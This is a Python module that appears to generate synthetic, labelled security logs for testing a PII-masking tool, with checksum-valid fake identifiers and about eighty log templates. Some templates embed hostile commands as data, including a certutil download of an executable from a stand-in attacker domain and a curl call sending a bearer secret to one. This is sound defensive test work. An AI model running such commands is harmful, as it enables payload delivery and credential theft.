"""Synthetic, labelled security logs. No real person, number or company is used.

Templates mark sensitive values as {KIND:field}. {KEEP:field} marks evidence that must stay
visible. The formats were written in batches. Each held-out batch was scored once before any rule
was changed for it (see FIRST_CONTACT in run.py), then kept here as a regression test.
"""

import random
import re
from dataclasses import dataclass

from maskharbour import checksums as ck

FIRST = "Sarah Liam Priya Oliver Mei Jack Aisha Noah Chloe Ravi Grace Ethan Zara Thomas Linh Hannah Omar Isla Nikhil Freya".split()
LAST = "Nguyen O'Brien Sharma Williams Chen Papadopoulos Hassan Kelly Ferreira Singh Taylor Kowalski Ibrahim Murphy Tran Anderson Costa Perera Wilson Mitchell".split()
STREETS = ["Wattle Street", "Banksia Road", "Harbour Parade", "Kookaburra Avenue", "Jacaranda Drive"]
SUBURBS = ["Parramatta NSW 2150", "Footscray VIC 3011", "Toowong QLD 4066", "Fremantle WA 6160"]
# Mostly names that are not in the package's own list of given names.
OTHER = ["Thandiwe Mokoena", "Bronte Fairweather", "Jarrah Coleman", "Sione Tupou", "Marek Zielinski", "Anouk Visser",
         "Kiet Pham", "Lerato Dube", "Matteo Ricci", "Ruby Lawson", "Farid Rahimi", "Deepa Iyer"]
SITES = ["FIN", "HR", "SYD", "MEL", "OPS"]


def _valid(rng, length, check, first="123456789"):
    while True:
        n = rng.choice(first) + "".join(rng.choice("0123456789") for _ in range(length - 1))
        if check(n):
            return n


def _group(n, *sizes):
    out, i = [], 0
    for s in sizes:
        out.append(n[i : i + s])
        i += s
    return " ".join(out)


def _iban(rng):
    body = f"3704004405{rng.randint(10**7, 10**8 - 1)}"
    return next(v for c in range(2, 99) if ck.iban(v := f"DE{c:02}{body}"))


def _cpf(rng):
    n = "".join(rng.choice("0123456789") for _ in range(9))
    n = next(v for c in range(100) if ck.cpf(v := f"{n}{c:02}"))
    return f"{n[:3]}.{n[3:6]}.{n[6:9]}-{n[9:]}"


def fields(rng: random.Random) -> dict[str, str]:
    f, last = rng.choice(FIRST), rng.choice(LAST)
    clean = last.replace("'", "")
    tfn, med = _valid(rng, 9, ck.tfn), _valid(rng, 10, ck.medicare, "23456")
    abn, acn = _valid(rng, 11, ck.abn), _valid(rng, 9, ck.acn)
    mob = "4" + "".join(rng.choice("0123456789") for _ in range(8))
    net = f"10.{rng.randint(1, 250)}.{rng.randint(0, 250)}"
    other = rng.choice(OTHER)
    not_tfn = _valid(rng, 9, lambda v: not ck.tfn(v) and not ck.acn(v))
    return {
        "n3": other, "u3": rng.choice([other.replace(" ", ".").lower(), (other[0] + other.split()[1]).lower()]),
        "first": f, "name": f"{f} {last}", "user": f"{f}.{clean}".lower(), "short": f"{f[0]}{clean}".lower(),
        "user2": f"{rng.choice(FIRST)}.{rng.choice(LAST).replace(chr(39), '')}".lower(),
        "host": f"{rng.choice(SITES)}-{rng.choice(['DC', 'WS', 'SRV'])}{rng.randint(1, 99):02}",
        "lhost": f"{rng.choice(['web', 'mail', 'jump'])}{rng.randint(1, 30):02}",
        "odd": rng.choice(["galah", "quokka", "numbat"]),
        "hss": f"HSS{rng.randint(1, 20):02}", "mme": f"MME{rng.randint(1, 20):02}", "dom": "acmebank.example", "nb": "ACME", "ip": f"{net}.{rng.randint(1, 254)}", "ip2": f"{net}.{rng.randint(1, 254)}",
        "pub": f"{rng.choice(['203.0.113', '198.51.100', '185.220.101'])}.{rng.randint(1, 254)}",
        "evil": rng.choice(["login-verify.example", "cdn-update.example", "mygov-refund.example"]),
        "mac": ":".join(f"{rng.randint(0, 255):02x}" for _ in range(6)),
        "tfn": tfn, "tfns": _group(tfn, 3, 3, 3), "med": med, "meds": _group(med, 4, 5, 1),
        "abn": abn, "abns": _group(abn, 2, 3, 3, 3), "acns": _group(acn, 3, 3, 3),
        "mob": "0" + mob, "mobs": _group("0" + mob, 4, 3, 3), "mobi": "+61" + mob, "mobm": "61" + mob,
        "land": f"(0{rng.choice('2378')}) 9{rng.randint(100, 999)} {rng.randint(1000, 9999)}",
        "card": _group(_valid(rng, 16, ck.luhn, "4"), 4, 4, 4, 4),
        "imsi": "505" + rng.choice(["01", "02", "03"]) + "".join(rng.choice("0123456789") for _ in range(10)),
        "imei": _valid(rng, 15, ck.luhn, "3"), "dob": f"{rng.randint(1, 28):02}/{rng.randint(1, 12):02}/{rng.randint(1950, 2005)}",
        "addr": f"{rng.randint(1, 200)} {rng.choice(STREETS)}, {rng.choice(SUBURBS)}",
        "pw": "Zx" + "".join(rng.choice("abcdefghjkmnp23456789!") for _ in range(10)),
        "ssn": f"{rng.randint(101, 665)}-{rng.randint(10, 99)}-{rng.randint(1000, 9999)}", "mrn": f"MRN{rng.randint(10**6, 10**7)}",
        "usph": f"({rng.randint(201, 989)}) {rng.randint(201, 989)}-{rng.randint(1000, 9999)}", "nhs": _group(_valid(rng, 10, ck.nhs), 3, 3, 4),
        "nino": f"{rng.choice(['AB', 'CE', 'JK', 'PR'])}{rng.randint(100000, 999999)}{rng.choice('ABCD')}", "sort": f"{rng.randint(10, 99)}-{rng.randint(10, 99)}-{rng.randint(10, 99)}",
        "iban": _iban(rng), "aad": _group(_valid(rng, 12, ck.aadhaar, "23456789"), 4, 4, 4), "pan": f"ABCP{rng.choice('ABCKST')}{rng.randint(1000, 9999)}F",
        "inph": f"+91 {rng.randint(70000, 99999)} {rng.randint(10000, 99999)}", "nic": f"{rng.randint(700000000, 999999999)}V",
        "sin": _group(_valid(rng, 9, ck.luhn9, "1234567"), 3, 3, 3), "cvv": str(rng.randint(100, 999)), "cpf": _cpf(rng),
        "imsiw": rng.choice(["41302", "23415", "31015", "40410"]) + "".join(rng.choice("0123456789") for _ in range(10)),
        "lat": f"-{rng.randint(10, 45)}.{rng.randint(10000, 99999)}", "track": f";4{rng.randint(10**14, 10**15 - 1)}=2812101{rng.randint(1000, 9999)}?",
        "bsb": f"{rng.randint(100, 999)}-{rng.randint(100, 999)}", "acct": str(rng.randint(10**7, 10**9)),
        "sha": "".join(rng.choice("0123456789abcdef") for _ in range(64)), "order": not_tfn,
        "epoch": str(1798600000 + rng.randint(0, 99999)), "cve": f"CVE-2026-{rng.randint(1000, 49999)}",
        "pid": str(rng.randint(300, 32000)), "t": f"{rng.randint(0, 23):02}:{rng.randint(0, 59):02}:{rng.randint(0, 59):02}",
    }  # fmt: skip


TEMPLATES = [
    "Dec 30 {t} {HOST:lhost} sshd[{pid}]: Failed password for {USER:user} from {KEEP:pub} port 50122 ssh2",
    "Dec 30 {t} {HOST:lhost} sshd[{pid}]: Accepted publickey for {USER:short} from {INT_IP:ip} port 50122 ssh2",
    '{"EventID":4625,"TargetUserName":"{USER:user}","TargetDomainName":"{DOMAIN:nb}","WorkstationName":"{HOST:host}","IpAddress":"{INT_IP:ip}","ts":{KEEP:epoch}}',
    "Failed login for {USER:user} on {HOST:host} from {INT_IP:ip}, then {KEEP:pub}",
    "{DOMAIN:nb}\\{USER:user} ran C:\\Users\\{USER:user}\\Downloads\\invoice.exe sha256={KEEP:sha}",
    "Ticket: {PERSON:name} ({USER:user}@{DOMAIN:dom}) says TFN {TFN:tfns} was typed into {KEEP:evil}",
    "customer={PERSON:name} medicare={MEDICARE:med} phone={PHONE:mob} order={KEEP:order}",
    "{HOST:mme} attach imsi={IMSI:imsi} msisdn={PHONE:mobm} imei={IMEI:imei} peer={KEEP:pub}",
    "waf block src={KEEP:pub} dst={INT_IP:ip} rule={KEEP:cve} host={KEEP:evil}",
    "payment abn {ABN:abns} card {CARD:card} bsb {BANK:bsb} account number {BANK:acct}",
    "POST /login password={SECRET:pw}&user={USER:user} from {INT_IP:ip}",
    "dhcp lease {INT_IP:ip} to {MAC:mac} ({HOST:host})",
    # The first held-out set. Its gaps were fixed, so it now belongs to dev.
    "type=USER_LOGIN msg=audit({epoch}.123:88): pid={pid} acct=\"{USER:user}\" exe=\"/usr/sbin/sshd\" hostname={KEEP:pub} res=failed",
    "CEF:0|Fortinet|FortiGate|7.4|13|login|5|suser={USER:short} src={INT_IP:ip} dst={KEEP:pub} shost={HOST:host}",
    "%ASA-6-113039: Group <VPN> User <{USER:user}> IP <{KEEP:pub}> AnyConnect parent session started.",
    "{INT_IP:ip} - {USER:user} [30/Dec/2026:{t} +1100] \"GET /report?id={KEEP:order} HTTP/1.1\" 200 5123",
    "{\"userPrincipalName\":\"{USER:user}@{DOMAIN:dom}\",\"ipAddress\":\"{KEEP:pub}\",\"deviceDetail\":{\"displayName\":\"{HOST:host}\"},\"riskState\":\"atRisk\"}",
    "Help desk note: spoke with {PERSON:name} on {PHONE:land}. Lives at {ADDRESS:addr}. DOB {DOB:dob}.",
    "Quarantined mail to {USER:short}@{DOMAIN:dom}: 'your medicare card {MEDICARE:meds} has expired' link http://{KEEP:evil}/renew",
    "DLP hit: outbound file contains {TFN:tfns} and {PHONE:mobs}, uploaded by {USER:user} to {KEEP:evil}",
    "Diameter ULA Session-Id=mme;{KEEP:epoch};{pid} User-Name={IMSI:imsi} Origin-Host={KEEP:evil}",
    "GTPv2 Create Session: subscriber {IMSI:imsi} calling {PHONE:mobi} from {KEEP:pub}",
    "Supplier ACN {ACN:acns} (ABN {ABN:abn}) changed bank details, new BSB {BANK:bsb}",
    "net use \\\\{HOST:host}\\payroll /user:{DOMAIN:nb}\\{USER:user} observed on {INT_IP:ip2}",
    "Slack export: {PERSON:name} wrote 'my login stopped working, call me on {PHONE:mobs}'",
    "Beacon every 60s from {HOST:odd} to {KEEP:pub}, hash {KEEP:sha}",
    "{PERSON:first} in payroll opened the attachment, then {HOST:host} contacted {KEEP:evil}",
    "scp backup.tgz {USER:short}@{INT_IP:ip}:/srv by cron at {t}, exploit check {KEEP:cve} clean",
    "Teams message from {USER:user2}: new joiner is {PERSON:name}, employee id {KEEP:order}",
    "mysql://{USER:short}:{SECRET:pw}@{INT_IP:ip}:3306/crm connection refused",
    # The second held-out set, moved here for the same reason.
    "Dec 30 {t} {HOST:lhost} su[{pid}]: pam_unix(su:auth): authentication failure; logname={USER:u3} uid=1000 euid=0 rhost={KEEP:pub}",
    "{\"eventName\":\"ConsoleLogin\",\"userIdentity\":{\"type\":\"IAMUser\",\"userName\":\"{USER:u3}\"},\"sourceIPAddress\":\"{KEEP:pub}\"}",
    "LEEF:2.0|Palo Alto|PAN-OS|11|vpn|usrName={USER:u3}\tsrc={INT_IP:ip}\tdst={KEEP:pub}\tidentHostName={HOST:host}",
    "Subject:\tSecurity ID:\tS-1-5-18 Account Name:\t{HOST:host}$ Account Domain:\t{DOMAIN:nb} Logon ID:\t0x3E7",
    "{USER:u3} added {USER:user2} to Domain Admins at {t}",
    "EDR: process rundll32.exe on {HOST:host} (owner {DOMAIN:nb}\\{USER:u3}) connected to {KEEP:pub}:443 sha256 {KEEP:sha}",
    "Caller {PERSON:n3} verified with Medicare {MEDICARE:med} and mobile {PHONE:mobs}, reset approved",
    "email from=<{USER:user}@{DOMAIN:dom}> to=<refunds@{KEEP:evil}> subject='TFN declaration {TFN:tfn}'",
    "SMSC submit from {PHONE:mobi} to {PHONE:mobm} imsi {IMSI:imsi} via {KEEP:pub}",
    "AMF01x: Registration request SUPI=imsi-{IMSI:imsi} PEI=imeisv-{IMEI:imei}1 gNB={INT_IP:ip}",
    "Refund to {PERSON:n3}, BSB {BANK:bsb} acct {BANK:acct}, address {ADDRESS:addr}",
    "invoice.pdf lists ABN: {ABN:abns}; card on file {CARD:card}; contact {PHONE:land}",
    "Zeek notice: SSL::Invalid_Server_Cert {INT_IP:ip} -> {KEEP:pub}:443/tcp server name {KEEP:evil} ts {KEEP:epoch}",
    "git push rejected for {USER:u3}: commit contains AWS_SECRET_ACCESS_KEY={SECRET:pw}",
    "{PERSON:n3} says her laptop {HOST:host} was stolen near {ADDRESS:addr}",
    "RADIUS Access-Reject User-Name=\"{USER:u3}\" Calling-Station-Id={MAC:mac} NAS-IP-Address={INT_IP:ip}",
    "Okta: user.session.start actor.alternateId={USER:u3}@{DOMAIN:dom} client.ipAddress={KEEP:pub} outcome=FAILURE",
    "ticket {KEEP:order} closed, {KEEP:cve} patched on {HOST:lhost} and {HOST:host}",
    # The third held-out set.
    "{KEEP:t} {HOST:lhost} vsftpd[{pid}]: [{USER:u3}] FAIL LOGIN: Client \"{KEEP:pub}\"",
    "<Data Name='SubjectUserName'>{USER:u3}</Data><Data Name='IpAddress'>{INT_IP:ip}</Data><Data Name='CommandLine'>certutil -urlcache http://{KEEP:evil}/a.exe</Data>",
    "date=2026-12-30 time={t} devname=\"{HOST:host}\" type=\"event\" user=\"{USER:u3}\" remip={KEEP:pub} action=\"tunnel-up\"",
    "GitHub audit: actor {USER:u3} disabled branch protection from {KEEP:pub}",
    "PowerShell on {HOST:host}: Get-ADUser {USER:u3} | Set-ADAccountPassword",
    "Voicemail from {PHONE:mobi}: hi it's {PERSON:n3}, my TFN is {TFN:tfns}, please ring me",
    "claims.csv row 4: {PERSON:n3},{DOB:dob},{MEDICARE:meds},{PHONE:mob}",
    "{HOST:hss} Diameter S6a AIR imsi {IMSI:imsi} result 5001 from {KEEP:evil}",
    "CDR a-party {PHONE:mobm} b-party {PHONE:mobi} cell 505-01-2231 imei {IMEI:imei}",
    "Sysmon EID 3 Image C:\\Windows\\System32\\cmd.exe User {DOMAIN:nb}\\{USER:u3} DestinationIp {KEEP:pub} Hash {KEEP:sha}",
    "Vendor {ABN:abn} asked to update remittance to BSB {BANK:bsb} Account {BANK:acct}, call {PHONE:land}",
    "smb: \\\\{HOST:lhost}\\finance$ mounted by {USER:user} from {INT_IP:ip}",
    "Proxy: {INT_IP:ip} {USER:u3} CONNECT {KEEP:evil}:443 blocked, order ref {KEEP:order}",
    "{PERSON:name} from HR forwarded {KEEP:evil} link, delivered to {USER:user2}@{DOMAIN:dom}",
    "curl -H 'Authorization: Bearer {SECRET:pw}' https://api.{KEEP:evil}/v1 run as {USER:u3} on {HOST:host}",
    # Batch 4, worldwide formats. Scored once before any change.
    "{\"patient\":\"{PERSON:n3}\",\"mrn\":\"{HEALTH_ID:mrn}\",\"ssn\":\"{SSN:ssn}\",\"dob\":\"{DOB:dob}\"} exported from {INT_IP:ip}",
    "Claim review: SSN {SSN:ssn}, phone {PHONE:usph}, denied by {USER:u3}",
    "NHS spine lookup {HEALTH_ID:nhs} by {USER:u3} from {INT_IP:ip}",
    "HMRC upload NINO {NATIONAL_ID:nino} account {BANK:acct} sort code {BANK:sort}",
    "Transfer to {IBAN:iban} approved, beneficiary {PERSON:n3}",
    "KYC failed: Aadhaar {AADHAAR:aad} PAN {TAX_ID:pan} mobile {PHONE:inph}",
    "NIC {NATIONAL_ID:nic} registered by {USER:u3} on {HOST:host}",
    "Payroll row; {PERSON:n3}; SIN {SIN:sin}; {KEEP:cve}",
    "checkout error card={CARD:card} cvv={SAD:cvv} order={KEEP:order} ip={KEEP:pub}",
    "Cadastro CPF {TAX_ID:cpf} consultado por {USER:u3}",
    "Roaming UE {IMSI:imsiw} attached via {KEEP:evil}, position lat={GEO:lat} seen",
    "swipe data {SAD:track} captured on {HOST:host} sha256 {KEEP:sha}",
    "courier to {ADDRESS:addr} signed by {PERSON:n3}",
]


@dataclass
class Sample:
    text: str
    spans: list[tuple[int, int, str]]
    template: int


def directory(path) -> None:
    """Write the staff and host list a real deployment would export from its own systems."""
    with open(path, "w", encoding="utf-8") as fh:
        for f in FIRST:
            for last in LAST:
                clean = last.replace("'", "")
                fh.write(f"PERSON,{f} {last}\nUSER,{f}.{clean}\nUSER,{f[0]}{clean}\n")
        for name in OTHER:
            f, last = name.split()
            fh.write(f"PERSON,{name}\nUSER,{f}.{last}\nUSER,{f[0]}{last}\n")
        for prefix in ("web", "mail", "jump"):
            fh.writelines(f"HOST,{prefix}{n:02}\n" for n in range(1, 31))
        fh.writelines(f"HOST,{h}\n" for h in ("galah", "quokka", "numbat"))


def build(count: int, seed: int) -> list[Sample]:
    rng = random.Random(seed)
    samples = []
    for i in range(count):
        template, values = TEMPLATES[i % len(TEMPLATES)], fields(rng)
        out, spans, pos, size = [], [], 0, 0
        for m in re.finditer(r"\{(?:([A-Z_]+):)?([a-z]\w*)\}", template):
            if m[2] not in values:
                continue
            piece = template[pos : m.start()] + values[m[2]]
            size += len(piece)
            out.append(piece)
            if m[1]:
                spans.append((size - len(values[m[2]]), size, m[1]))
            pos = m.end()
        samples.append(Sample("".join(out) + template[pos:], spans, i % len(TEMPLATES)))
    return samples
